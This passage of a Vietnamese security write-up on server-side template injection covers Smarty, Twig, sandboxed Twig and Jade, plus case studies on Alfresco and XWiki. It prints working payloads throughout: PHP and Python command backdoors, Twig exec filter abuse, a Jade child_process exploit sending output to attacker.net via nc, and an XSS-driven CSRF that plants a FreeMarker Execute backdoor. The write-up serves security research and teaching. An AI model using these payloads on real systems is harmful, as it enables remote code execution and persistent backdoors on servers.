//`return Smarty_Internal_Extension_Config::clearConfig($this, $varname);`
`Smarty_Internal_Extension_Config::clearConfig(...)`: Đây là một lời gọi tới một phương thức tĩnh trong một lớp nội bộ của Smarty. Lớp này chịu trách nhiệm thực hiện logic chính của việc xóa cấu hình.
`$this`: Tham số này truyền chính Object hiện tại vào phương thức tĩnh. Điều này cho phép phương thức tĩnh truy cập và thao tác với các thuộc tính của đối tượng Smarty đang được sử dụng.
`$varname`: Tham số này được truyền từ phương thức `clearConfig` ban đầu, để chỉ ra biến cấu hình nào cần xóa

Khai thác cuối cùng được thiết kế để ghi đè lên file dễ bị tấn công bằng 1 backdoor, trông như sau:
```
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

**F. Twig**

Twig là một ngôn ngữ PHP Template phổ biến khác. Nó có những hạn chế tương tự như chế độ bảo mật mặc định của Smarty, với một vài hạn chế đáng kể bổ sung - ko thể gọi các static method và giá trị trả về từ tất cả các hàm đều được ép kiểu thành chuỗi. Điều này có nghĩa là chúng ta ko thể sử dụng các hàm để lấy tham chiếu Object như đã làm với `self::clearConfig()` của Smarty. Không giống như Smarty, Twig đã documented Object self của chính nó (`_self`) nên chúng ta ko cần phải brute force bất kì tên biến nào cả.
Object `_self` ko chứa bất kỳ Method hữu ích nào, nhưng có thuộc tính `env` tham chiếu đến đối tượng [Twig_Environment](https://github.com/twigphp/Twig/blob/e22fb8728b395b306a06785a3ae9b12f3fbc0294/lib/Twig/Environment.php), điều này có vẻ hứa hẹn hơn. Method [setCache](https://github.com/twigphp/Twig/blob/e22fb8728b395b306a06785a3ae9b12f3fbc0294/lib/Twig/Environment.php#L233) trên `Twig_Environment` có thể được sử dụng để thay đổi đường dẫn mà Twig cố gắng tải và thực thi các Template đã biên dịch (file PHP). Do đó, một cuộc tấn công rõ ràng là tạo ra lỗ hổng Remote File Include bằng cách thiết lập vị trí `cache` thành `remote server`:
```
{{_self.env.setCache("ftp://attacker.net:2121")}}
{{_self.env.loadTemplate("backdoor")}}
```
Tuy nhiên, các phiên bản PHP hiện đại mặc định vô hiệu hoá việc inclusion các remote files thông qua [allow_url_include](http://php.net/manual/en/filesystem.configuration.php), vì vậy cách tiếp cận này ko mấy hữu ích

Xem xét mã nguồn kỹ hơn cho thấy một lệnh gọi đến hàm [call_user_func](http://php.net/manual/en/function.call-user-func.php) nguy hiểm ở dòng 874, trong phương thức [getFilter](https://github.com/twigphp/Twig/blob/e22fb8728b395b306a06785a3ae9b12f3fbc0294/lib/Twig/Environment.php#L874). Miễn là chúng ta kiểm soát được các đối số của hàm này, nó có thể được sử dụng để gọi các hàm PHP tuỳ ý
```
public function getFilter($name){
    [cắt]
    foreach($this->filterCallbacks as $callback){
        if(false !== $filter = call_user_func($callback, $name)){
            return $filter;
        }
    }
    return false;
}

public function registerUndefinedFilterCallback($callable){
    $this->filterCallbacks[] = $callable;
}
```

//`getFilter($name)`: Phương thức này tìm kiếm một bộ lọc theo tên. Nếu không tìm thấy, nó sẽ duyệt qua một mảng các callback (`$this->filterCallbacks`) để tìm một hàm có thể xử lý bộ lọc đó
`foreach($this->filterCallbacks as $callback)`: Vòng lặp này duyệt qua từng hàm callback đã được đăng ký.
`if(false !== $filter = call_user_func($callback, $name))`: Dòng này thực thi callback.
`call_user_func($callback, $name)`: Gọi hàm callback, truyền tên bộ lọc $name làm tham số.
`false !== $filter = ...`: Nếu hàm callback trả về một giá trị khác false, giá trị đó sẽ được gán cho biến `$filter`.
`return $filter`: Nếu tìm thấy bộ lọc hợp lệ, nó sẽ được trả về.
`return false`: Nếu không tìm thấy, hàm sẽ trả về false
//`registerUndefinedFilterCallback($callable)`: Phương thức này cho phép bạn đăng ký một hàm callback mới vào mảng `$this->filterCallbacks`
`$callable`:Tham số này có thể là tên hàm hoặc một mảng chứa đối tượng và tên phương thức.
`$this->filterCallbacks[] = $callable` Hàm callback được thêm vào cuối mảng, chờ được gọi khi có một bộ lọc không xác định.

Do đó việc thực thi lệnh shell tuỳ ý chỉ là vấn đề đăng ký `exec` như 1 filter callback, sau đó gọi `getFilter`

```
{{_self.env.registerUndefinedFilterCallback("exec")}} 
{{_self.env.getFilter("id")}}

uid=1000(k) gid=1000(k) groups=1000(k),10(wheel)
```
![image](https://hackmd.io/_uploads/rkgvR65dlx.png)

**G. Twig (sandboxed)**
Twig's sandbox đưa ra thêm những hạn chế. Nó vô hiệu hoá việc truy xuất thuộc tính (no attribute retrieval) và thêm 1 WhiteList các hàm và lệnh gọi phương thức (Method call whitelist), do đó, theo mặc định, chúng ta hoàn toàn ko thể gọi bất kỳ hàm nào, ngay cả các phương thức trên 1 đối tượng do nhà phát triển cung cấp. Xét về bản chất, điều này khiến việc khai thác trở nên gần như bất khả thi.
![image](https://hackmd.io/_uploads/SkJRCa9_eg.png)

Thật ko may, [source](https://github.com/twigphp/Twig/blob/d63ac2088e8d30137cde10f310ab89b06dab916b/lib/Twig/Sandbox/SecurityPolicy.php#L83) lại cho thấy 1 câu chuyện khác:
```
public function checkMethodAllowed($obj, $method){
    if($obj instanceof Twig_TemplateInterface || $obj instanceof Twig_Markup){
        return true;
    }
}
```
Nhờ đoạn mã trên, ta có thể gọi bất kỳ phương thức nào trên các Object implements Twig_TemplateInterface, bao gồm cả `_self`. Phương thức `displayBlock` của đối tượng `_self` cung cấp 1 tiện ích cấp cao:
```
public function displayBlock($name, array $context, array $blocks = array(), $useBlocks = true)
{
    $name = (string) $name;
    if ($useBlocks && isset($blocks[$name])) {
        $template = $blocks[$name][0];
        $block = $blocks[$name][1];
    } elseif (isset($this->blocks[$name])) {
        $template = $this->blocks[$name][0];
        $block = $this->blocks[$name][1];
    } else {
        $template = null;
        $block = null;
    }
    if (null !== $template) {
        try {
            $template->$block($context, $blocks);
        } catch (Twig_Error $e) {
```
Lệnh gọi `$template->$block($context, $blocks);` có thể bị lạm dụng để bỏ qua WhiteList của hàm và gọi bất kỳ phương thức nào trên bất kỳ Object nào mà người dùng có thể tham chiếu đến. Đoạn mã sau sẽ gọi phương thức vulnerabilityMethod trên đối tượng userObject mà ko cần đối số:
```
{{_self.displayBlock("id",[],{"id":[userObject,"vulnerableMethod"]})}}
```
![image](https://hackmd.io/_uploads/ByKIy0qugg.png)

Không thể sử dụng phương thức này để khai thác phương thức `Twig_Environment->getFilter()` đã dùng trước đó vì ko có cách nào để lấy tham chiếu đến Object `Environment`. Tuy nhiên, điều này có nghĩa là chúng ta có thể gọi các phương thức trên bất kỳ Object nào mà nhà phát triển đã truyền vào mẫu - các thuộc tính của Object `_context` có thể được lặp lại để xem có bất kỳ thuộc tính hữu ích nào nằm trong phạm vi hay ko. Ví dụ XWiki sau đây minh hoạ cách khai thác 1 Class do nhà phát triển cung cấp

**H. Jade**

[Jade](http://jade-lang.com/) là một Template Engine phổ biến của Node.js. Trang web [CodePen.io](http://codepen.io/) cho phép người dùng gửi Template bằng nhiều ngôn ngữ khác nhau theo thiết kế, và phù hợp để minh hoạ quy trình khai thác blackbox thuần tuý. Để xem mô tả trực quan các bước sau, vui lòng tham khảo video trình bày
Trước tiên hãy xác nhận việc thực thi Template:
```
= 7*7

49
```
Xác định vị trí của Object `self`
```
= root

[object global] 
```
Tìm cách để liệt kê các thuộc tính và chức năng của object:
```
- var x = root
- for(var prop in x)
    , #{prop}


, ArrayBuffer, Int8Array, Uint8Array, Uint8ClampedArray... global, process, GLOBAL, root
```

Khám phá các đối tượng tiềm năng:
```
- var x = root.process
- for(var prop in x)
    , #{prop}

, title, version, moduleLoadList... mainModule, setMaxListeners, emit, once
```
Bypass các biện pháp đối phó tầm thường:
```
- var x = root.process.mainModule
- for(var prop in x)
    , #{prop}

CodePen removed the words below from your Jade because they could be used to do bad things. Please remove them and try again.
->process
->mainModule
```
```
- var x = root.process
- x = x.mainModule
- for(var prop in x)
    , #{prop}

, id, exports, parent, filename, loaded, children, paths, load, require, _compile 
```
Xác định những functions hữu ích:
```
- var x = root.process
- x = x.mainModule.require
- x('a')

Cannot find module 'a' 
```
Exploit:
```
- var x = root.process
- x = x.mainModule.require
- x = x('child_process')
= x.exec('id | nc attacker.net 80')
```
![image](https://hackmd.io/_uploads/ry12ZV5_xg.png)


**I. CASE STUDY: Alfresco**
[Alfresco](https://www.alfresco.com/) là 1 hệ thống quản lý content (CMS) hướng đến người dùng doanh nghiệp. Người dùng có đặc quyền thấp có thể kết nối lỗ hổng stored XSS trong hệ thống bình luận với việc Template Injection FreeMarker để chiếm quyền shell trên máy chủ web. 
`<img ='><svg onload="alert(1)"'>`
Payload FreeMarker được tạo trước đó có thể được sử dụng trực tiếp mà ko cần chỉnh sửa, nhưng tôi đã mở rộng nó thành 1 backdoor cổ điển thực thi nội dung của chuỗi truy vấn dưới dạng lệnh shell:
```
<#assign ex="freemarker.template.utility.Execute"?new()> 
${ ex(url.getArgs())}
```
Người dùng có đặc quyền thấp ko có quyền chỉnh sửa mẫu, nhưng lỗ hổng stored XSS có thể được sử dụng để buộc quản trị viên cài đặt backdoor cho chúng tôi. Tôi đã tiêm đoạn mã JS sau để thực hiện Cross-site Request Forery:
```
tok = /Alfresco-CSRFToken=([^;]*)/.exec(document.cookie)[1];

tok = decodeURIComponent(tok)

do_csrf = new XMLHttpRequest();

do_csrf.open("POST","http://"+document.domain+":8080/share/proxy/alfresco/api/node/workspace/SpacesStore/59d3cbdc-70cb-419e-a325-759a4c307304/formprocessor",false);

do_csrf.setRequestHeader('Content-Type','application/json; charset=UTF-8');

do_csrf.setRequestHeader('Alfresco-CSRFToken',tok);

do_csrf.send('{"prop_cm_name":"folder.get.html.ftl","prop_cm_content":"&lgt;#assign ex=\\"freemarker.template.utility.Execute\\"?new()> ${ ex(url.getArgs())}","prop_cm_description":""}');
```
![image](https://hackmd.io/_uploads/S1GYb0cOle.png)

Giá trị GUID của các Template có thể thay đổi giữa các bản cài đặt, nhưng người dùng có quyền hạn thấp có thể dễ dàng nhìn thấy thông qua 'Data Dictionary'. Ngoài ra, người dùng quản trị bị hạn chế khá nhiều về các hành động họ có thể thực hiện, không giống như các ứng dụng khác, nơi quản trị viên được cố ý trao toàn quyền kiểm soát webserver

![image](https://hackmd.io/_uploads/H1L9OE9ulx.png)
Lưu ý rằng theo documentation của Adlfresco, SELinux sẽ ko làm gì để hạn chế shell kết quả:

Nếu bạn đã cài đặt Alfresco bằng setip wizard, alfresco.sh script có trong quá trình cài đặt sẽ vô hiệu hoá tính năng Security-Enhanced Linux (SELinux) trên toàn hệ thống
`http://docs.alfresco.com/5.0/tasks/alfresco-start.html`

**K. CASE STUDY: XWiki Enterprise**

XWiki Enterprise là một wiki chuyên nghiệp giàu tính năng. Trong cấu hình mặc định, người dùng ẩn danh có thể đăng ký tài khoản trên đó và chỉnh sửa các trang wiki, có thể chứa mã Template Velocity được nhúng. Điều này khiến nó trở thành một mục tiêu tuyệt vời cho Template Injection. Tuy nhiên, payload Velocity chung được tạo trước đó sẽ không hoạt động, vì trình trợ giúp `$class` không khả dụng.

XWiki có nhận xét sau về Velocity:

```
Nó ko yêu cầu các quyền đặc biệt bởi vì nó chạy trong 1 Sandbox, và nó chỉ liên kết với một vài Object tin cậy, và mỗi lời gọi API sẽ kiểm tra các quyền được cấu hình trong wiki, cấm truy cập vào các tài nguyên hoặc những hoạt động mà người dùng hiện tại ko được phép truy xuất/thực hiện. Các ngôn ngữ scripting khác yêu cầu người dùng viết script phải có Programming Rights để thực thi chúng, nhưng ngoại trừ điều kiện tiên quyết ban đầu này, quyền truy cập được cập cho tất cả các tài nguyên trên máy chủ.
...
Nếu ko có quyền lập trình, ko thể khởi tạo các Object mới, ngoại trừ các Object theo nghĩa đen và các Object được cung cấp an toàn bởi các API XWiki.T Tuy nhiên, API XWiki đủ mạnh để cho phép phát triển an toàn một loạt các ứng dụng, nếu "the XWiki way" được thực hiện đúng cách
...
Programming Rights ko bắt buộc xem một page chứa script yêu cầu quyền lập trình, quyền này chỉ cần thiết khi tiết kiệm thời gian 
http://platform.xwiki.org/xwiki/bin/view/DevGuide/Scripting
```
Nói cách khác, XWiki ko chỉ hỗ trợ Velocity - nó cũng hỗ trợ cả unsandboxed Groovy and Python scripting. Tuy nhiên, những phương thức này chỉ dành cho người dùng có quyền lập trình. Điều này rất hữu ích vì nó biến việc leo thang đặc quyền thành việc thực thi mã tùy ý. Vì chúng ta chỉ có thể sử dụng Velocity, nên chúng ta bị giới hạn trong các [API XWiki](http://platform.xwiki.org/xwiki/bin/view/ScriptingDocumentation/).

Class `$doc` có một số phương thức rất thú vị - những độc giả tinh ý có thể nhận ra một lỗ hổng bảo mật tiềm ẩn trong những điều sau:

Tác giả nội dung của một trang wiki là người dùng đã chỉnh sửa lần cuối. Sự hiện diện của các phương thức `save` và `saveAsAuthor` riêng biệt ngụ ý rằng phương thức `save` không lưu dưới dạng tác giả, mà là người hiện đang xem trang. Nói cách khác, một người dùng có đặc quyền thấp có thể tạo một trang wiki mà khi được người dùng có quyền lập trình xem, nó sẽ tự động sửa đổi và lưu các sửa đổi với các quyền đó. Để chèn backdoor Python sau:
```
{{python}}from subprocess import check_output
q = request.get('q') or 'true'
q = q.split(' ')
print ''+check_output(q)+''
{{/python}}
```
![image](https://hackmd.io/_uploads/SJow705uxx.png)

Chúng ta chỉ cần bọc bên ngoài bằng 1 số code để lấy được quyền quản trị viên 
```
innocent content
{{velocity}}
#if( $doc.hasAccessLevel("programming") )
    $doc.setContent("
        innocent content
        {{python}}from subprocess import check_output
        q = request.get('q') or 'true'
        q = q.split(' ')
        print ''+check_output(q)+''
        {{/python}}
    ")
    $doc.save()
#end
{{/velocity}}
```
Ngay khi một trang wiki có nội dung này được xem bởi người dùng có quyền lập trình, nó sẽ tự động tạo backdoor. Bất kỳ người dùng nào xem trang đó sau đó đều có thể sử dụng nó để thực thi các lệnh shell tùy ý:
![image](https://hackmd.io/_uploads/S1hLQT9uxl.png)
Dù tôi chọn cách khai thác `$doc.sav`, nhưng đây không phải là Method API duy nhất đầy hứa hẹn. Các Method hữu ích khác bao gồm:
`$xwiki.getURLContent("http://internal-server.net")`
`$request.getCookie("password").getValue()`
và `$services.csrf.getToken()`


`https://freemarker.apache.org/docs/api/freemarker/template/utility/Execute.html#%3Cinit%3E()`
